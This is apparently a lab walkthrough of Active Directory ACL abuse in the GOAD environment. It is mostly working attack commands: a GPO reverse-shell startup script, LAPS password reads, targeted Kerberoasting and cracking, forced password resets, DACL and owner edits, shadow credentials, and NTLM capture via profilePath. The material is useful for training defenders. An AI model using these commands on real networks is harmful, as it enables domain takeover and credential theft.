# ACL Abuses

## GPO Abuse

```
Get-GPO -All
```

![north-gpo-enumeration](../../images/ad/goad/north-gpo-enumeration.png)

```powershell
Get-GPPermission -Name "StarkWallpaper" -All
```

![north-gpo-permissions-enumeration](../../images/ad/goad/north-gpo-permissions-enumeration.png)

`samwell.tarly` has read and write permission on the `StarkWallpaper` GPO.

`samwell.tarly` cannot RDP to 10.1.0.11; having its password, it's possible to inject its network credentials using `runas` and open the **Microsoft Management Console** (`mmc.exe`) from another user session in order to edit the GPO:

```shell
runas.exe /netonly /user:NORTH\samwell.tarly mmc.exe
```

![north-gpo-startup-script](../../images/ad/goad/north-gpo-startup-script.png)

The script `reverse.ps1` will open a reverse shell each time a user logs in.

Note that this GPO applies to all authenticated users:

![north-gpo-security-filtering](../../images/ad/goad/north-gpo-security-filtering.png)

Force GPO applying:

```shell
gpupdate /force
```


## LAPS Password

While doing some enumeration, the group SPY is found to have `ReadLAPSPassword` privileges, allowing members to read LAPS password for BRAAVOS.

![braavos-bloodhoud-spy-readlapspassword](../../images/ad/goad/braavos-bloodhoud-spy-readlapspassword.png)

Get LAPS password :

```shell
# With pyLAPS
python3 ./pyLAPS.py --action get -d "SEVENKINGDOMS.local" -u "cersei.lannister" -p "il0vejaime" --dc-ip 10.1.0.12

# With NetExec
nxc ldap 10.1.0.12  -u 'SEVENKINGDOMS.local\cersei.lannister' -p il0vejaime --module laps
```

![braavos-get-laps-password-1](../../images/ad/goad/braavos-get-laps-password-1.png)

## Targeted Kerberoast

Enumerating `missandei` rights with `BloodHound`, it's noticed that this account has `GenericAll` permissions on `khal.drogo`; this allows to perform a targeted kerberoast attack against this user.

![essos-targetedkerberoast-enum](../../images/ad/goad/essos-targetedkerberoast-enum.png)

```shell
targetedKerberoast.py -v -d 'essos.local' -u 'missandei' -p 'fr3edom'
```

![essos-targetedkerberoast](../../images/ad/goad/essos-targetedkerberoast.png)

Cracking `khal.drogo` TGS:

```shell
hashcat -m 13100 khaldogo.targetedkerberoasting /usr/share/wordlists/rockyou.txt
```

![essos-targetedkerberoast-crack](../../images/ad/goad/essos-targetedkerberoast-crack.png)

Password for `khal.drogo` is `horse`.


## Force Change Password

Since `khal.drogo` has `GenericAll` rights on `viserys.targaryen`, it can also force a password change for this account:

![essos-shadow-credential-enum](../../images/ad/goad/essos-shadow-credential-enum.png)


Set a new password for `viserys.targaryen` with `net`; new password will be `password`:

```shell
net rpc password "viserys.targaryen" -U "essos.local"/"khal.drogo" -S "meereen.essos.local"
```

![acl-force-change-password-change-password](../../images/ad/goad/acl-force-change-password-change-password.png)

Check new credentials are valid with `NetExec`:

```shell
nxc smb meereen.essos.local -u 'viserys.targaryen' -p 'password'
```

![acl-force-change-password-check-password](../../images/ad/goad/acl-force-change-password-check-password.png)

## ACL Chain 1

![acl-chain-1-path](../../images/ad/goad/acl-chain-1-path.png)


`tywin.lannister` -> `ForceChangePassword` -> `jaime.lannister`

Force change password with `net`:

```shell
net rpc password "jaime.lannister" -U "sevenkingdoms.local"/"tywin.lannister" -S "kingslanding.sevenkingdoms.local"
```

![acl-chain-1-change-password](../../images/ad/goad/acl-chain-1-change-password.png)

`jaime.lannister` -> `GenericWrite` -> `joffrey.baratheon`


Perform a targeted kerberoasting attack with `targetedKerberoast.py`:

```shell
python3 targetedKerberoast.py -v -d 'sevenkingdoms.local' -u 'jaime.lannister' -p 'password123'
```

![acl-chain-1-targeted-kerberoasting](../../images/ad/goad/acl-chain-1-targeted-kerberoasting.png)

Crack the recovered hash with `hashcat`:

```shell
hashcat -m 13100 jeoffrey.baratheon.txt /usr/share/wordlists/rockyou.txt 
```

![acl-chain-1-ticket-cracking](../../images/ad/goad/acl-chain-1-ticket-cracking.png)

`jeoffrey.baratheon` -> `WriteDacl` -> `tyron.lannister`

Edit DACL on `tyron.lannister` adding `FullControl` for  `jeoffrey.baratheon` with Impacket's `dacledit`:

```shell
impacket-dacledit -action 'write' -rights 'FullControl' -principal 'joffrey.baratheon' -target 'tyron.lannister' 'sevenkingdoms.local'/'joffrey.baratheon':'1killerlion'
```

![acl-chain-1-dacl-edit](../../images/ad/goad/acl-chain-1-dacl-edit.png)

Perform a shadow credentials attack with `certipy-ad` abusing granted `FullControl` privileges:

```shell
certipy-ad shadow auto -username joffrey.baratheon@sevenkingdoms.local -p 1killerlion -account tyron.lannister
```

![acl-chain-1-shadow-credentials](../../images/ad/goad/acl-chain-1-shadow-credentials.png)

Pass-the-ticket to check authentication against the DC:

```shell
export KRB5CCNAME=tyron.lannister.ccache 
nxc smb kingslanding.sevenkingdoms.local -u tyron.lannister -k --use-kcache
```

![acl-chain-1-shadow-credentials-check](../../images/ad/goad/acl-chain-1-shadow-credentials-check.png)

Restore DACL with Impacket's `dacledit`:

```shell
impacket-dacledit -action 'restore' -file dacledit-20250317-082720.bak -target 'tyron.lannister' 'sevenkingdoms.local'/'joffrey.baratheon':'1killerlion'
```

![acl-chain-1-dacl-restore](../../images/ad/goad/acl-chain-1-dacl-restore.png)

## ACL Chain 2

![acl-chain-2-path](../../images/ad/goad/acl-chain-2-path.png)


`tyron.lannister` -> `AddSelf` -> `Small Council`

Abuse `AddSelf` right by adding `tyron.lannister` to `Small Council` with `bloodyAD`:

```shell
bloodyAD --host "10.1.0.10" -d "sevenkingdoms.local" -u "tyron.lannister" -p "aad3b435b51404eeaad3b435b51404ee:b3b3717f7d51b37fb325f7e7d048e998" add groupMember "Small Council" "tyron.lannister"
```

![acl-chain-2-addself-smallcouncil](../../images/ad/goad/acl-chain-2-addself-smallcouncil.png)

`SmallCouncil` -> `AddMember` -> `DragonStone`

Since `Small Council` can `AddMember` on `DragonStone`, `tyron.lannister` can now add himself to the latter using `bloodyAD`:

```shell
bloodyAD --host "10.1.0.10" -d "sevenkingdoms.local" -u "tyron.lannister" -p "aad3b435b51404eeaad3b435b51404ee:b3b3717f7d51b37fb325f7e7d048e998" add groupMember "DragonStone" "tyron.lannister"
```

![acl-chain-2-addmember-dragonstone](../../images/ad/goad/acl-chain-2-addmember-dragonstone.png)

`DragonStone` -> `WriteOwner` -> `KingsGuard`

Since `DragonStone` can `WriteOwner` on `KingsGuard`, `tyron.lannister` can now set himself as the owner to the latter using Impacket's `owneredit`:

```shell
impacket-owneredit -action write -new-owner 'tyron.lannister' -target 'KingsGuard' -hashes aad3b435b51404eeaad3b435b51404ee:b3b3717f7d51b37fb325f7e7d048e998 'sevenkingdoms.local'/'tyron.lannister'
```

![acl-chain-2-check-owner](../../images/ad/goad/acl-chain-2-check-owner.png)

Confirm current owner is `tyron.lannister`:

```shell
impacket-owneredit -action read -target 'KingsGuard' -hashes aad3b435b51404eeaad3b435b51404ee:b3b3717f7d51b37fb325f7e7d048e998 'sevenkingdoms.local'/'tyron.lannister'
```

![acl-chain-2-change-owner](../../images/ad/goad/acl-chain-2-change-owner.png)

Now that `tyron.lannister` owns `KingsGuard`, can grant himself `WriteMembers` rights:

```shell
impacket-dacledit -action 'write' -rights 'WriteMembers' -principal 'tyron.lannister' -target 'KingsGuard' -hashes aad3b435b51404eeaad3b435b51404ee:b3b3717f7d51b37fb325f7e7d048e998 'sevenkingdoms.local'/'tyron.lannister' 2>/dev/null
```

![acl-chain-2-add-writemembers-kingsguard](../../images/ad/goad/acl-chain-2-add-writemembers-kingsguard.png)

And then, he can add himself to `KingsGuard` with `bloodAD`:

```shell
bloodyAD --host "10.1.0.10" -d "sevenkingdoms.local" -u "tyron.lannister" -p "aad3b435b51404eeaad3b435b51404ee:b3b3717f7d51b37fb325f7e7d048e998" add groupMember "KingsGuard" "tyron.lannister"
```

![acl-chain-2-add-member-kingsguard](../../images/ad/goad/acl-chain-2-add-member-kingsguard.png)

Being part of `KingsGuard`, `tyron.lannister` can perform a shadow credentials attack on `stannis.baratheon`:

```shell
certipy-ad shadow auto -username tyron.lannister@sevenkingdoms.local -hashes aad3b435b51404eeaad3b435b51404ee:b3b3717f7d51b37fb325f7e7d048e998 -account stannis.baratheon
```

![acl-chain-2-shadow-credentials-stannisbaratheon](../../images/ad/goad/acl-chain-2-shadow-credentials-stannisbaratheon.png)

`stannis.baratheon` -> `GenericAll` -> `kingslanding.sevenkingdoms.local`

Since `stannis.baratheon` has `GenericAll` rights on `kingslanding.sevenkingdoms.local`, it's possible to perform resource-based constrained delegation to impersonate a domain admin and pwn the DC:

![acl-chain-2-stannisbaratheon-genericall-kingslanding](../../images/ad/goad/acl-chain-2-stannisbaratheon-genericall-kingslanding.png)


## GenericWrite - profilePath

Since `jaime.lannister` has `GenericWrite` permissions on `joffrey.baratheon`, she can edit any attribute, such has `profilePath` that will be set to a user controlled SMB server:

```shell
bloodyAD --host "10.1.0.10" -d "sevenkingdoms.local" -u "jaime.lannister" -p "password123" set object 'joffrey.baratheon' profilePath -v '//10.1.0.4/share'
```

Simulate a RDP connection with `joffrey.baratheon` in order to intercept the NTLM hashes with `responder`:

![acl-generic-write-profilePath](../../images/ad/goad/acl-generic-write-profilePath.png)